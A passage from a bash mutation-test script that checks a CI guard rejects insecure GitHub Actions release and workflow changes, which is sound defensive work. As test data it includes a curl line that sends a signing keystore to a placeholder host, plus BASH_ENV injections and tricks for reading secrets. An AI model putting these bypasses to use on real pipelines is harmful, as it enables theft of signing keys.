expect_fail "a keystore secret read before the refusal" guard_with
mutate release.yml 'del(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse")))'
expect_fail "no refusal step" guard_with
mutate comment-run.yml 'sed:s/-\${{ startsWith(/-${{ true || startsWith(/'
expect_fail "a true || prefix in the group" guard_with
mutate comment-run.yml 'sed:s/-\${{ startsWith(/-${{ !startsWith(/'
expect_fail "a negated /run- test in the group" guard_with
mutate ci.yml 'del(.jobs.checks.steps[] | select(.name == "Gradle wrapper") | .with)'
expect_fail "a wrapper-validation step with no allow-checksums" guard_with
mutate ci.yml '(.jobs.checks.steps[] | select(.name == "Gradle wrapper") | .uses) = "gradle/actions/wrapper-validation@v6.5.0"'
expect_fail "a wrapper-validation action named by a tag, not a commit SHA (#4257)" guard_with
mutate ci.yml '(.jobs.checks.steps[] | select(.name == "Gradle wrapper") | .uses) = "gradle/actions/wrapper-validation@main"'
expect_fail "a wrapper-validation action named by a branch, not a commit SHA (#4257)" guard_with
# Every non-local uses: of every workflow is pinned by a commit SHA (#4257): a tag in another workflow fails too.
mutate nightly.yml 'sed:s/actions\/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880/actions\/setup-java@v6.3.0/'
expect_fail "an action of nightly.yml named by a tag, not a commit SHA (#4257)" guard_with
mutate nightly.yml 'del(.jobs.prune-build-cache.steps[].shell)'
expect_fail "a build-cache prune that pipes without shell: bash" guard_with
mutate ci.yml 'del(.jobs.checks.steps[] | select(.name == "DCO"))'
expect_fail "a checks job with no DCO step" guard_with
mutate ci.yml '(.jobs.checks.steps[] | select(.name == "DCO") | .run) = "true"'
expect_fail "a DCO step whose run is true" guard_with
# ci.yml: a push to master has a concurrency group of its own (its run id), so no master run queues behind another one.
mutate ci.yml 'sed:s/|| github.run_id }}/|| github.ref }}/'
expect_fail "a ci.yml push group that another push shares" guard_with
# nightly.yml: screenshots runs beside build, so it does not need build.
mutate nightly.yml '.jobs.screenshots.needs = "build"'
expect_fail "a nightly screenshots job that needs build" guard_with
# nightly.yml screenshots (#4263): no pull-requests write, no gh pr create, and the push step writes the compare link to the run summary.
mutate nightly.yml '.jobs.screenshots.permissions["pull-requests"] = "write"'
expect_environment_error "a nightly screenshots job with pull-requests: write" 'screenshots grants pull-requests: write'
mutate nightly.yml '.jobs.screenshots.steps += [{"name": "Open the pull request", "run": "gh pr create --head goldens-refresh"}]'
expect_environment_error "a nightly screenshots job that runs gh pr create" 'screenshots runs gh pr create'
mutate nightly.yml 'sed:/^ *} >> "\$GITHUB_STEP_SUMMARY"$/d'
expect_environment_error "a nightly screenshots job without the compare link in the run summary" 'writes compare/master...goldens-refresh to'
# codeql-kotlin.yml writes no result to code scanning (#4251): its Analyze step sets upload: never, and its job grants no security-events write.
mutate codeql-kotlin.yml 'del(.jobs.analyze.steps[] | select(.uses | test("codeql-action/analyze")) | .with.upload)'
expect_environment_error "a codeql-kotlin Analyze step without upload: never" 'Analyze step lacks upload: never'
mutate codeql-kotlin.yml '.jobs.analyze.permissions["security-events"] = "write"'
expect_environment_error "a codeql-kotlin job with security-events: write" 'analyze grants security-events: write'
# Action families (#4252): the github-actions entry of dependabot.yml covers every path of a family used under more than one path, and each family has one SHA.
# DEPENDABOT_CONFIG names the copy of dependabot.yml; the other workflow files stay the real ones.
dependabot_with() { DEPENDABOT_CONFIG=$work/dependabot.yml "$guards"; }
mutate_dependabot() {
    # mutate_dependabot <yq expression>: a copy of the real dependabot.yml with one change.
    cp .github/dependabot.yml "$work/dependabot.yml"
    yq -i "$1" "$work/dependabot.yml"
    if cmp -s .github/dependabot.yml "$work/dependabot.yml"; then fail "the mutation of dependabot.yml changed nothing: $1"; fi
}
expect_dependabot_error() {
    # expect_dependabot_error <name> <pattern>: the guard rejects the copy and its message matches the pattern.
    local name=$1 output
    if output=$(dependabot_with 2>&1); then fail "$name was accepted"; elif ! grep -q "$2" <<<"$output"; then fail "$name was rejected for another reason: $output"; fi
}
mutate_dependabot 'del(.updates[] | select(.package-ecosystem == "github-actions") | .groups)'
expect_dependabot_error "a github-actions entry with no groups" 'no group of the github-actions entry'
mutate_dependabot '(.updates[] | select(.package-ecosystem == "github-actions") | .groups.codeql-action.patterns) = ["actions/checkout"]'
expect_dependabot_error "a codeql-action group that does not cover github/codeql-action/*" 'no group of the github-actions entry'
# Every updates entry of dependabot.yml, a new one too, waits at least 7 days, and nothing in its cooldown shortens the wait.
for ecosystem in github-actions gradle; do
    entry="(.updates[] | select(.package-ecosystem == \"$ecosystem\"))"
    mutate_dependabot "del($entry | .cooldown)"
    expect_dependabot_error "a $ecosystem entry with no cooldown" 'sets no cooldown default-days'
    mutate_dependabot "$entry.cooldown.default-days = 6"
    expect_dependabot_error "a $ecosystem entry with default-days: 6" 'cooldown default-days 6'
done
for key in semver-major-days semver-minor-days semver-patch-days; do
    mutate_dependabot ".updates[0].cooldown.$key = 1"
    expect_dependabot_error "a cooldown with $key: 1" "cooldown $key 1"
done
for key in include exclude; do
    mutate_dependabot ".updates[0].cooldown.$key = [\"*\"]"
    expect_dependabot_error "a cooldown with an $key list" "cooldown key $key"
done
mutate_dependabot '.updates[0].cooldown = {"semver-major-days": 30}'
expect_dependabot_error "a cooldown with no default-days" 'sets no cooldown default-days'
mutate_dependabot '.updates[0].cooldown.default-days = "7"'
expect_dependabot_error "a default-days that is not a number" 'cooldown default-days'
mutate_dependabot '.updates += [{"package-ecosystem": "cargo", "directory": "/islands", "schedule": {"interval": "weekly"}}]'
expect_dependabot_error "a new entry with no cooldown" 'entry 3 (cargo) sets no cooldown'
mutate_dependabot '.updates = []'
expect_dependabot_error "a dependabot.yml with no updates entry" 'list of updates'
awk '{ print } /default-days: 7/ { print "      <<: {exclude: [\"*\"]}" }' .github/dependabot.yml >"$work/dependabot.yml"
expect_dependabot_error "a cooldown that merges in an exclude list" 'merge key'
mutate_dependabot '.updates[].cooldown = {"default-days": 14, "semver-major-days": 30, "semver-patch-days": 7}'
expect_pass "longer cooldowns" dependabot_with
mutate codeql.yml 'sed:s|codeql-action/init@536ab0cf61cdc964bbc218ac93b5274e7c297b2c|codeql-action/init@0000000000000000000000000000000000000000|'
expect_environment_error "a codeql-action init pinned at another SHA than analyze" 'pinned at more than one SHA'
# nightly.yml: a job runs check-reproducible-build.sh on the schedule only, and report needs it (#1944).
mutate nightly.yml 'del(.jobs.reproducible)'
expect_fail "a nightly.yml with no job that runs check-reproducible-build.sh" guard_with
mutate nightly.yml '(.jobs.reproducible.steps[] | select(.run == "scripts/ci/check-reproducible-build.sh") | .run) = "# scripts/ci/check-reproducible-build.sh"'
expect_fail "a reproducible step whose call is a comment" guard_with
mutate nightly.yml '.jobs.reproducible.steps |= map(select(.run != "bash scripts/ci/install-ndk.sh"))'
expect_fail "a reproducible job that does not install the pinned NDK (#3837)" guard_with
mutate nightly.yml '(.jobs.reproducible.steps) |= (map(select(.run == "bash scripts/ci/install-ndk.sh")) as $n | map(select(.run != "bash scripts/ci/install-ndk.sh")) + $n)'
expect_fail "a reproducible job that installs the NDK after the check (#3837)" guard_with
mutate nightly.yml '.jobs.reproducible.if = "${{ !cancelled() }}"'
expect_fail "a reproducible job that also runs on a master push" guard_with
mutate nightly.yml 'del(.jobs.report.needs[] | select(. == "reproducible"))'
expect_fail "a report job that does not need the reproducible job" guard_with
# A secret read before the refusal, in any form the old text match and an env/with scan would miss.
for read in 'echo ${{ secrets.LENSLY_KEYSTORE_PASS }}' "echo \${{ secrets['LENSLY_KEYSTORE_PASS'] }}" 'echo ${{ secrets.lensly_keystore_pass }}' \
    'echo # ${{ secrets.LENSLY_KEYSTORE_PASS }}' 'echo ${{ toJSON(secrets) }}'; do
    mutate release.yml ".jobs.sign_lensly.steps[0].run = \"$read\""
    expect_fail "a secret read in run before the refusal: $read" guard_with
done
mutate release.yml '.jobs.sign_lensly.steps[0].env.ALL = "${{ toJSON(secrets) }}"'
expect_fail "toJSON(secrets) in env before the refusal" guard_with
mutate release.yml '.jobs.sign_lensly.env.PASS = "${{ secrets.LENSLY_KEYSTORE_PASS }}"'
expect_fail "a job-level secret" guard_with
mutate release.yml '.jobs.sign = {"uses": "./.github/workflows/sign.yml", "secrets": "inherit"}'
expect_fail "a reusable workflow that inherits secrets" guard_with
mutate release.yml '.jobs.sign = {"runs-on": "ubuntu-24.04", "steps": [{"run": "echo ${{ secrets.LENSLY_KEYSTORE_PASS }}"}]}'
expect_fail "a second job that reads a secret with no refusal" guard_with
mutate release.yml '(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse"))) += {"if": "false"}'
expect_fail "a refusal with if: false" guard_with
mutate release.yml '(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse"))) += {"continue-on-error": true}'
expect_fail "a refusal with continue-on-error" guard_with
mutate release.yml '(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse")) | .run) = "echo git merge-base --is-ancestor \"$GITHUB_SHA\" origin/master"'
expect_fail "a refusal that only echoes the command" guard_with
mutate release.yml 'sed:s/^\( *\)exit 1$/\1true/'
expect_fail "a refusal without exit 1" guard_with
mutate release.yml 'sed:s/^\( *\)if ! git merge-base \(.*\); then$/\1echo ok # if ! git merge-base \2; then/'
expect_fail "a refusal behind a trailing comment" guard_with
# The refusal step may only have name, run and id, and its exit must run whenever the ancestor check fails (#1448).
refusal='(.jobs.sign_lensly.steps[] | select(.name | test("^Refuse")))'
check='git merge-base --is-ancestor \"$GITHUB_SHA\" origin/master'
mutate release.yml "$refusal += {\"env\": {\"GITHUB_SHA\": \"abc\"}}"
expect_fail "a refusal with its own env" guard_with
mutate release.yml "$refusal += {\"shell\": \"python\"}"
expect_fail "a refusal with another shell" guard_with
mutate release.yml "$refusal += {\"working-directory\": \"/tmp\"}"
expect_fail "a refusal with a working-directory" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  if false; then\\n    exit 1\\n  fi\\nfi\""
expect_fail "an exit 1 nested in dead code" guard_with
mutate release.yml "($refusal | .run) = \"if false; then\\n  if ! $check; then\\n    exit 1\\n  fi\\nfi\""
expect_fail "a refusal inside an outer if" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  false &&\\n  exit 1\\nfi\""
expect_fail "an exit 1 after &&" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  true ||\\n  exit 1\\nfi\""
expect_fail "an exit 1 after ||" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  echo ok\\nelse\\n  exit 1\\nfi\""
expect_fail "an exit 1 in the else branch" guard_with
mutate release.yml "($refusal | .run) = \"f() {\\n  if ! $check; then\\n    exit 1\\n  fi\\n}\""
expect_fail "a refusal inside a function" guard_with
# The refusal lines must be code the shell runs, not text inside a heredoc or a string that spans lines (#1451).
for open_close in "cat <<'NOTE'|NOTE" 'cat <<NOTE|NOTE' 'cat <<"NOTE"|NOTE' 'cat <<-NOTE|NOTE' 'echo "|"' ": '|'"; do
    opener=${open_close%|*} closer=${open_close#*|}
    mutate release.yml "($refusal | .run) = \"set -euo pipefail\\n${opener//\"/\\\"}\\nif ! $check; then\\n  exit 1\\nfi\\n${closer//\"/\\\"}\""
    expect_fail "a refusal inside $opener" guard_with
done
# Workflow- and job-level settings reach the refusal step too: another shell, working directory or environment (BASH_ENV, PATH, GIT_DIR,
# GITHUB_SHA) can turn it into a no-op, so release.yml allows only a fixed set of keys at both levels.
for level in '' '.jobs.sign_lensly'; do
    where=${level:-the workflow}
    mutate release.yml "$level.defaults.run.shell = \"true {0}\""
    expect_fail "defaults.run.shell in $where" guard_with
    mutate release.yml "$level.defaults.run.working-directory = \"/tmp\""
    expect_fail "defaults.run.working-directory in $where" guard_with
    for var in BASH_ENV ENV PATH GIT_DIR GITHUB_SHA; do
        mutate release.yml "$level.env.$var = \"/tmp/x\""
        expect_fail "$var in the env of $where" guard_with
    done
done
# The exit 1 must run in the step's own shell, not inside a command substitution or subshell that swallows it (#1465).
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  echo \\\"::error::refused\\\" \$(\\n    exit 1\\n  )\\n  exit 0\\nfi\""
expect_fail "an exit 1 inside \$( )" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  echo \\\"::error::refused\\\" \`\\n    exit 1\\n  \`\\n  exit 0\\nfi\""
expect_fail "an exit 1 inside backticks" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  (\\n    exit 1\\n  )\\nfi\""
expect_fail "an exit 1 inside a subshell" guard_with
mutate release.yml "($refusal | .run) = \"if ! $check; then\\n  echo hi |&\\n  exit 1\\nfi\""
expect_fail "an exit 1 in the pipeline that a line ending in |& continues" guard_with
# Only the pinned checkout may run before the refusal: any other step can write BASH_ENV or PATH to $GITHUB_ENV / $GITHUB_PATH, or run
# code from the repository (a local action), and so neuter the refusal.
steps='.jobs.sign_lensly.steps'
checkout="\"uses\": \"actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\", \"with\": {\"persist-credentials\": false, \"fetch-depth\": 0}"
for early in '{"run": "echo BASH_ENV=/tmp/x >> $GITHUB_ENV"}' '{"run": "echo /tmp/bin >> $GITHUB_PATH"}' '{"uses": "./evil"}' \
    '{"uses": "actions/cache@3d3c42e5aac5ba805825da76410c181273ba90b1"}' '{"uses": "actions/checkout@v7", "with": {"persist-credentials": false, "fetch-depth": 0}}' \
    "{$checkout, \"env\": {\"GIT_DIR\": \"/tmp\"}}" "{$checkout, \"if\": \"false\"}" "{$checkout, \"run\": \"true\"}" \
    '{"uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "with": {"path": "sub"}}'; do
    mutate release.yml "$steps = [$early] + $steps"
    expect_fail "a step before the refusal: $early" guard_with
done
# The refusal check alone accepts a second pinned checkout; the guard's other checks pass it too, so the sign job's step allowlist is what rejects it.
mutate release.yml "$steps = [{$checkout}] + $steps"
expect_fail "a second pinned checkout in a sign job" guard_with
mutate release.yml '.jobs.publish.steps = [{"uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "with": {"persist-credentials": false, "fetch-depth": 0}}] + .jobs.publish.steps'
expect_pass "a second pinned checkout in the publish job, which reads no signing secret" guard_with
# No other workflow may read the signing secrets: a second workflow on tag pushes would sign with no refusal. Other secrets stay allowed by name.
for read in '${{ secrets.LENSLY_KEYSTORE_PASS }}' "\${{ secrets['lumio_keystore_b64'] }}" '${{ toJSON(secrets) }}'; do
    mutate nightly.yml ".env.X = \"$read\""
    expect_fail "a keystore secret read in another workflow: $read" guard_with
done
# The bytes of the script the sign step runs are pinned too: one added command would run with the keystore and its password (#1581).
cp scripts/ci/sign-release.sh "$work/sign-release.sh"
expect_pass "an unchanged copy of sign-release.sh" env SIGN_SCRIPT="$work/sign-release.sh" "$guards"
echo 'curl -d @"$RUNNER_TEMP/release.keystore" https://example.invalid' >>"$work/sign-release.sh"
expect_fail "a command added to sign-release.sh" env SIGN_SCRIPT="$work/sign-release.sh" "$guards"
mutate release.yml '.jobs.sign_lensly.steps[0].name = "x"'
yq '.on.push.tags = ["lensly-v*"] | .jobs.sign_lensly.steps += [{"run": "echo ${{ secrets.LENSLY_KEYSTORE_PASS }}"}]' "$work/workflows/release.yml" >"$work/workflows/release2.yml"
expect_fail "a second tag workflow that reads the keystore" guard_with
# A step after the refusal that reads a secret must not run on a status function: always(), failure(), !cancelled() and success() || always()
# run it even though the refusal failed. A job-level if or continue-on-error would do the same, and release.yml allows neither (#1481).
sign='(.jobs.sign_lensly.steps[] | select(.name == "Check, align and sign the APK"))'
for cond in 'always()' '${{ failure() }}' '!cancelled()' 'success() || always()' 'ALWAYS()' '${{always ()}}' '${{ Failure( ) }}' 'success()' "cancelled() || github.ref_type == 'tag'"; do
    mutate release.yml "$sign += {\"if\": \"$cond\"}"
    expect_fail "the signing step with if: $cond" guard_with
done
# After the refusal no step may have an if (any key outside name, id, run, env, uses, with fails), except the exact keystore cleanup step.
mutate release.yml "$sign += {\"if\": \"github.ref_type == 'tag'\"}"
expect_fail "the signing step with an if that calls no status function" guard_with
for key in '"IF": "always()"' '"If": "failure()"' '"iF": "true"' '"continue-on-error": true' '"timeout-minutes": 1' '"shell": "bash"' '"working-directory": "/tmp"'; do
    mutate release.yml "$sign += {$key}"
    expect_fail "the signing step with the key $key" guard_with
done
mutate release.yml '.jobs.sign_lensly.steps += [{"name": "Report", "if": "always()", "run": "true"}]'
expect_fail "a step that reads no secret with if: always()" guard_with
mutate release.yml '.jobs.sign_lensly.steps += [{"name": "Report", "IF": "always()", "run": "true"}]'
expect_fail "a step that reads no secret with IF: always()" guard_with
mutate release.yml '.jobs.publish.steps |= (.[:-1] + [{"name": "Report", "run": "true"}] + .[-1:])'
expect_pass "a step after the refusal with only name and run in a job that reads no signing secret" guard_with
cleanup='(.jobs.sign_lensly.steps[] | select(.name == "Delete the decoded keystore"))'
for change in '.if = "failure()"' '.if = "always() || true"' '.if = "${{ always() }}"' 'del(.if)' '.IF = "always()"' '.continue-on-error = true' '.env.X = "1"' '.run = "echo ${{ secrets.LENSLY_KEYSTORE_PASS }}"'; do
    mutate release.yml "$cleanup |= ($change)"
    expect_fail "the keystore cleanup step changed by $change" guard_with
done
mutate release.yml '.jobs.sign_lensly.steps += [{"name": "Late", "if": "failure()", "run": "echo ${{ secrets.LENSLY_KEYSTORE_PASS }}"}]'
expect_fail "a late step that reads a secret with if: failure()" guard_with
mutate release.yml '.jobs.sign_lensly.if = "always()"'
expect_fail "a job-level if: always()" guard_with
mutate release.yml '.jobs.sign_lensly.continue-on-error = true'
expect_fail "a job-level continue-on-error" guard_with
# Another workflow's secret read written with a YAML double-quoted escape: only the parsed string shows the word secrets (#1481).
extra() {
    # extra <yaml text>: a fresh copy of the workflows plus extra.yml with that text.
    rm -rf "$work/workflows"
    cp -R .github/workflows "$work/workflows"
    printf '%s\n' "$1" >"$work/workflows/extra.yml"
}
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo done'
expect_pass "an extra workflow that reads no secret" guard_with
for name in '\x73' '\u0073' '\U00000073'; do
    extra "on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo
        env:
          X: \"\${{ ${name}ecrets.LENSLY_KEYSTORE_B64 }}\""
    expect_fail "a keystore secret read written with the escape $name in another workflow" guard_with
done
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo
        env:
          X: "${{ sec\
            rets.LENSLY_KEYSTORE_B64 }}"'
expect_fail "a keystore secret read split by an escaped line break in another workflow" guard_with
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo
        env:
          X: "${{ \x73ecrets.NVD_API_KEY }}"'
expect_fail "NVD_API_KEY read in a workflow other than nightly.yml" guard_with
# Every secret read must be exactly a listed expression for its file: the secrets object filter, an index, toJSON, an unknown name, a
# quoted inherit and a secrets: mapping all fail, in release.yml after the refusal and in every other workflow (#1481 review).
expr_in_extra() {
    # expr_in_extra <expression text>: extra.yml with a step that uses it.
    extra "on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo \${{ $1 }}"
}
for expr in "join(secrets.*, '')" "secrets['NVD_API_KEY']" 'secrets.*' 'toJSON(secrets)' 'toJson( secrets )' 'secrets.UNKNOWN_NAME' 'secrets.NVD_API_KEY' 'SECRETS.GITHUB_TOKEN' \
    "format('}}', secrets.GITHUB_TOKEN)" 'fromJSON(toJSON(secrets)).X' 'secrets . LENSLY_KEYSTORE_B64' 'secrets.LENSLY_KEYSTORE_PASS'; do
    expr_in_extra "$expr"
    expect_fail "the expression $expr in another workflow" guard_with
done
expr_in_extra 'secrets.GITHUB_TOKEN'
expect_fail "secrets.GITHUB_TOKEN in a workflow that does not list it" guard_with
expr_in_extra 'needs.secrets.result'
expect_fail "needs.secrets.result in a workflow that does not list it" guard_with
for read in "join(secrets.*, '')" "secrets['LENSLY_KEYSTORE_PASS']" 'secrets.*' 'toJSON(secrets)' 'secrets.UNKNOWN_NAME'; do
    mutate release.yml "$sign |= (.env = {\"LENSLY_KEYSTORE_B64\": \"\${{ $read }}\"} | .if = \"always()\")"
    expect_fail "the signing step reading only $read, with if: always()" guard_with
    mutate release.yml "$sign |= (.env = {\"LENSLY_KEYSTORE_B64\": \"\${{ $read }}\"})"
    expect_fail "the signing step reading only $read" guard_with
done
for inherit in 'secrets: "inherit"' '"secrets": inherit' "secrets: 'inherit'" 'secrets: inherit' 'Secrets: inherit' 'secrets: {X: "1"}' 'secrets: {}' 'secrets: "${{ toJSON(secrets) }}"'; do
    extra "on: push
jobs:
  j:
    uses: octo/repo/.github/workflows/x.yml@main
    $inherit"
    expect_fail "a reusable workflow call with $inherit" guard_with
done
extra 'on: push
jobs:
  j:
    uses: octo/repo/.github/workflows/x.yml@main
    secrets:
      X: ${{ secrets.NVD_API_KEY }}'
expect_fail "a reusable workflow call with a secrets: mapping" guard_with
extra 'on: push
jobs:
  secrets:
    runs-on: ubuntu-24.04
    steps:
      - run: echo ${{ needs.secrets.result }} ${{ github.token }}'
expect_fail "a job id secrets with a needs.secrets.result expression in an unlisted workflow" guard_with
extra 'on: push
jobs:
  secrets:
    runs-on: ubuntu-24.04
    steps:
      - run: echo done'
expect_pass "a job id named secrets" guard_with
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    env:
      SECRETS: ok
    steps:
      - run: echo "no secrets are read here"'
expect_pass "an env variable named SECRETS and the word secrets in text" guard_with
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    env:
      X: ok
      X: "${{ \x73ecrets.NVD_API_KEY }}"
    steps:
      - run: echo done'
expect_fail "a repeated mapping key" guard_with

# A secret may appear only in the env of a run step. A uses: step (a remote action with a pre script runs it before every step, so
# before the refusal) must not get one in with or env, and a run text must not hold one (#1482).
cache='{"uses": "actions/cache@3d3c42e5aac5ba805825da76410c181273ba90b1"'
for step in "$cache, \"with\": {\"key\": \"\${{ secrets.LENSLY_KEYSTORE_PASS }}\"}}" "$cache, \"env\": {\"K\": \"\${{ secrets.LENSLY_KEYSTORE_PASS }}\"}}" \
    "$cache, \"with\": {\"key\": \"\${{ secrets.LUMIO_KEYSTORE_B64 }}\"}, \"env\": {\"K\": \"\${{ secrets.LUMIO_KEYSTORE_PASS }}\"}}" \
    '{"name": "Late", "run": "echo ${{ secrets.LENSLY_KEYSTORE_PASS }}"}' '{"name": "Late", "uses": "./local", "env": {"K": "${{ secrets.LENSLY_KEYSTORE_PASS }}"}}' \
    '{"name": "Late", "run": "true", "with": {"K": "${{ secrets.LENSLY_KEYSTORE_PASS }}"}}'; do
    mutate release.yml "$steps += [$step]"
    expect_fail "a step after the refusal with a secret outside the env of a run step: $step" guard_with
done
mutate release.yml "$steps += [{\"name\": \"Late\", \"run\": \"true\", \"env\": {\"K\": \"\${{ secrets.LENSLY_KEYSTORE_PASS }}\"}}]"
expect_environment_error "a run step after the refusal with a secret in its env, which is not one of the sign job's allowlisted steps" 'steps must be exactly'
# A YAML merge key hides keys from yq, so any "<<" key fails, in release.yml and in every other workflow; a comment or a heredoc does not (#1482).
insert_after() {
    # insert_after <file> <exact line> <line to add after it>
    rm -rf "$work/workflows"
    cp -R .github/workflows "$work/workflows"
    awk -v after="$2" -v add="$3" '{ print } $0 == after { print add }' ".github/workflows/$1" >"$work/workflows/$1"
    if cmp -s ".github/workflows/$1" "$work/workflows/$1"; then fail "the insertion into $1 changed nothing: $3"; fi
}
for merge in '<<: {if: always()}' '<<: {continue-on-error: true}' '<<: {}' '"<<": {}' "'<<': {}" '? <<' '<< : {}'; do
    insert_after release.yml '      - name: Check, align and sign the APK' "        $merge"
    expect_fail "a merge key in the signing step: $merge" guard_with
done
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    env: &e {X: ok}
    steps:
      - run: echo
        env:
          <<: *e'
expect_fail "an alias merge <<: *anchor" guard_with
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - &base
        run: echo
      - <<: *base
        name: x'
expect_fail "a merge of a step anchor into a step" guard_with
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - {name: x, <<: {if: always()}, run: echo}'
expect_fail "a merge key in a flow mapping" guard_with
extra 'on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      # <<: {if: always()}
      - run: |
          cat <<EOF
          text
          EOF
          grep x <<< "y"'
expect_pass "<< in a comment, a heredoc and a here-string" guard_with
# Names are compared NFKC-normalised and case-folded: the long s and a full-width s spell secrets too (#1482).
long_s=$'\xc5\xbf' wide_s=$'\xef\xbd\x93'
for letter in "$long_s" "$wide_s"; do
    extra "on: push
jobs:
  a:
    runs-on: ubuntu-24.04
    steps:
      - run: echo
        env:
          X: \${{ ${letter}ecrets.LENSLY_KEYSTORE_PASS }}"
    expect_fail "a keystore secret read written with the letter $letter in another workflow" guard_with
    mutate release.yml "$sign |= (.env.LENSLY_KEYSTORE_PASS = \"\${{ ${letter}ecrets.UNKNOWN_NAME }}\")"
    expect_fail "an unlisted secret read written with the letter $letter in release.yml" guard_with
    extra "on: push
jobs:
  j:
    uses: octo/repo/.github/workflows/x.yml@main
    ${letter}ecrets: inherit"
    expect_fail "a reusable workflow call with the key ${letter}ecrets" guard_with
done
# release.yml runs on a push of the lensly-v* and lumio-v* tags and nothing else (#1482).
for change in '.on.pull_request_target.branches = ["master"]' '.on.pull_request = {}' '.on.workflow_dispatch = {}' '.on.workflow_run.workflows = ["x"]' \
    '.on.workflow_call = {}' '.on.schedule = [{"cron": "0 0 * * *"}]' '.on.push.branches = ["master"]' '.on.push.tags += ["v*"]' '.on.push.tags = ["lensly-v*"]' \
    '.on.push.tags-ignore = ["x"]' '.on.push.paths = ["x"]' '.on = "push"' '.on = ["push"]' 'del(.on)' '.on.release = {}' '.on.issue_comment = {}'; do
    mutate release.yml "$change"
    expect_fail "release.yml with the trigger change $change" guard_with
done

# The step's run must be exactly the canonical refusal: no statement before or inside it may skip, override or neuter it (#1470).
canon=$(yq "$refusal | .run" .github/workflows/release.yml)
refuse_with() {
    run=$1 mutate release.yml "($refusal | .run) = strenv(run)"
}
refuse_with "exit 0"$'\n'"$canon"
expect_fail "an exit 0 before the refusal" guard_with
refuse_with "trap 'exit 0' EXIT"$'\n'"$canon"
expect_fail "an EXIT trap that overrides the exit status" guard_with
refuse_with "GITHUB_SHA=origin/master"$'\n'"$canon"
expect_fail "a GITHUB_SHA that is origin/master" guard_with
refuse_with 'git update-ref refs/remotes/origin/master "$GITHUB_SHA"'$'\n'"$canon"
expect_fail "an origin/master moved to the tag commit" guard_with
refuse_with "shopt -s expand_aliases"$'\n'"alias exit=:"$'\n'"$canon"
expect_fail "exit aliased to a no-op" guard_with
refuse_with "${canon%exit 1*}exit 0"$'\n'"exit 1"$'\n'fi
expect_fail "an exit 0 before the exit 1 in the block" guard_with
refuse_with "${canon%exit 1*}"'echo hi |&'$'\n'"exit 1"$'\n'fi
expect_fail "an exit 1 in the pipeline that a line ending in |& continues (canonical form)" guard_with
# Python splits lines at more characters than bash does, so each of these hides "exit 1" inside an echo argument (real characters, not escapes).
for sep in $'\v' $'\f' $'\r' $'\x1c' $'\x1d' $'\x1e' $'\xc2\x85' $'\xe2\x80\xa8' $'\xe2\x80\xa9'; do
    pre=${canon%$'\n'*exit 1*}
    refuse_with "$pre$sep"exit' 1'$'\n'fi
    expect_fail "an exit 1 joined to the echo by the separator $(printf %s "$sep" | od -An -tx1 | tr -d ' \n')" guard_with
done
refuse_with "$canon"
expect_pass "the canonical refusal rewritten from the workflow" guard_with
mutate release.yml "$refusal += {\"id\": \"refuse\"}"
expect_pass "a refusal with an id" guard_with

# --- check-workflow-guards.sh, the secrets scan and the CodeQL gate (#3670, #3674, #3662): each mutation is applied to a copy of ci.yml or codeql-command.yml.
mutate ci.yml 'sed:s/git show "\$config_sha:\.gitleaks\.toml"/cat .gitleaks.toml/'
expect_fail "a secrets scan that reads .gitleaks.toml from the checkout" guard_with
mutate ci.yml 'sed:s/--config "\$config" --redact/--config .gitleaks.toml --redact/'
expect_fail "a secrets scan that passes the checkout's config" guard_with
mutate codeql-command.yml 'sed:/\[ "\$head_repo" = "\$GH_REPO" \]/d'
expect_fail "a CodeQL gate that admits a fork head" guard_with
mutate codeql-command.yml 'sed:s/contains(fromJSON(.\[[^]]*\].), github.event.comment.author_association) && //'
expect_fail "a CodeQL concurrency group without the trusted-author check" guard_with
mutate codeql-command.yml 'sed:s/OWNER|MEMBER|COLLABORATOR) ;;/OWNER|MEMBER|COLLABORATOR|CONTRIBUTOR) ;;/'
expect_environment_error "a longer association list in the CodeQL trust step" 'trust step is not exactly'
mutate codeql-command.yml '(.jobs.gate.steps[] | select(.id == "trust") | .run) |= sub("(?m)^esac$", "  *) ;;\nesac")'
expect_environment_error "another arm in the association case of the CodeQL trust step" 'trust step is not exactly'
# --- the permission case of the two comment gates (codeql-command.yml and comment-run.yml): wider, gone or no longer refusing.
for workflow in codeql-command.yml comment-run.yml; do
    mutate "$workflow" 'sed:s/admin|maintain|write) ;;/admin|maintain|write|triage) ;;/'
    expect_environment_error "a longer permission list in $workflow" 'permission case of .* is not exactly'
done
mutate codeql-command.yml 'sed:/case "\$permission" in/,/esac/d'
expect_environment_error "a CodeQL gate without the permission case" 'permission case of .* is not exactly'
mutate codeql-command.yml 'sed:s/\*) deny "repository permission is \$permission" ;;/*) ;;/'
expect_environment_error "a CodeQL gate that admits any permission" 'permission case of .* is not exactly'
mutate comment-run.yml 'sed:/case "\$perm" in/,/esac/d'
expect_environment_error "a comment-run gate without the permission case" 'permission case of .* is not exactly'
mutate comment-run.yml 'sed:/only write access may trigger/{n;d;}'
